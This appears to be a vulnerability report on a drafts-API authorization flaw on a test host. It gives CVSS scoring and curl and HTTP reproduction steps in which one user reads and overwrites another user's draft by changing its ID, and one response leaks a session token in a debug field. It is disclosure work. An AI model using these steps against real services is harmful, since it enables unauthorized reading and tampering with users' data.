# IDOR in the drafts API lets any user read and overwrite another user's draft

| Field | Value |
| --- | --- |
| Asset | https://app.example.test (scope not checked) |
| Weakness | CWE-639: Authorization Bypass Through User-Controlled Key |
| CVSS 4.0 | 5.3 Medium `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:L/VI:L/VA:N/SC:N/SI:N/SA:N` |
| CVSS 3.1 | 5.4 Medium `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:N` |

**Impact:** Any signed-in user can read and replace the content of another user's unpublished draft.

## Test accounts

| Account | Role | Session |
| --- | --- | --- |
| User A | Attacker | `<USER_A_SESSION>` |
| User B | Owns the data | `<USER_B_SESSION>` |

## Steps to reproduce

### Step 1 (setup): Create a draft and note its ID (10482).

As User B. Reconstructed from the finding's evidence, not captured: check it before submitting.

**Request**

```http
POST /api/v2/drafts HTTP/1.1
Host: app.example.test
Cookie: session=<USER_B_SESSION>
Content-Type: application/json

{"title":"Q3 plan","body":"Original text"}
```

```bash
curl -i -s -g --path-as-is \
  -X 'POST' \
  'https://app.example.test/api/v2/drafts' \
  -H 'Cookie: session=<USER_B_SESSION>' \
  -H 'Content-Type: application/json' \
  -H 'Expect:' \
  --data-raw '{"title":"Q3 plan","body":"Original text"}'
```

**Response**

```http
HTTP/1.1 201 Created
Content-Type: application/json

{"id":10482,"title":"Q3 plan"}
```

### Step 2: Read User B's draft by its ID.

As User A. A capture file was saved for this request.

**Request**

```http
GET /api/v2/drafts/10482 HTTP/1.1
Host: app.example.test
Cookie: session=<USER_A_SESSION>

```

```bash
curl -i -s -g --path-as-is \
  -X 'GET' \
  'https://app.example.test/api/v2/drafts/10482' \
  -H 'Cookie: session=<USER_A_SESSION>'
```

**Response**

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"id":10482,"owner":"user-b","title":"Q3 plan","body":"Original text","debug":{"owner_session":"<REDACTED_CREDENTIAL_1>"}}
```

### Step 3: Overwrite the draft.

As User A. A capture file was saved for this request.

**Request**

```http
PUT /api/v2/drafts/10482 HTTP/1.1
Host: app.example.test
Cookie: session=<USER_A_SESSION>
Content-Type: application/json

{"body":"Replaced by User A"}
```

```bash
curl -i -s -g --path-as-is \
  -X 'PUT' \
  'https://app.example.test/api/v2/drafts/10482' \
  -H 'Cookie: session=<USER_A_SESSION>' \
  -H 'Content-Type: application/json' \
  -H 'Expect:' \
  --data-raw '{"body":"Replaced by User A"}'
```

**Response**

```http
HTTP/1.1 204 No Content
```

### Step 4 (verify): Reload the draft and see User A's text.

As User B. A capture file was saved for this request.

**Request**

```http
GET /api/v2/drafts/10482 HTTP/1.1
Host: app.example.test
Cookie: session=<USER_B_SESSION>

```

```bash
curl -i -s -g --path-as-is \
  -X 'GET' \
  'https://app.example.test/api/v2/drafts/10482' \
  -H 'Cookie: session=<USER_B_SESSION>'
```

**Response**

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"id":10482,"title":"Q3 plan","body":"Replaced by User A"}
```

### Step 5 (negative control): List drafts: User B's draft is not among User A's own.

As User A. A capture file was saved for this request.

**Request**

```http
GET /api/v2/drafts HTTP/1.1
Host: app.example.test
Cookie: session=<USER_A_SESSION>

```

```bash
curl -i -s -g --path-as-is \
  -X 'GET' \
  'https://app.example.test/api/v2/drafts' \
  -H 'Cookie: session=<USER_A_SESSION>'
```

**Response**

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"drafts":[{"id":10477,"title":"Notes"}]}
```

## CVSS 4.0 basis

| Metric | Value | Basis |
| --- | --- | --- |
| Attack vector (AV) | Network | Evidence: step 2 |
| Attack complexity (AC) | Low | Evidence: step 2 |
| Attack requirements (AT) | None | Assumption: No precondition observed |
| Privileges required (PR) | Low | Evidence: step 2 |
| User interaction (UI) | None | Evidence: step 2 |
| Confidentiality, vulnerable system (VC) | Low | Evidence: step 2 |
| Integrity, vulnerable system (VI) | Low | Evidence: steps 3 and 4 |
| Availability, vulnerable system (VA) | None | Assumption: Availability not tested |
| Confidentiality, subsequent systems (SC) | None | Assumption: Downstream not tested |
| Integrity, subsequent systems (SI) | None | Assumption: Downstream not tested |
| Availability, subsequent systems (SA) | None | Assumption: Downstream not tested |
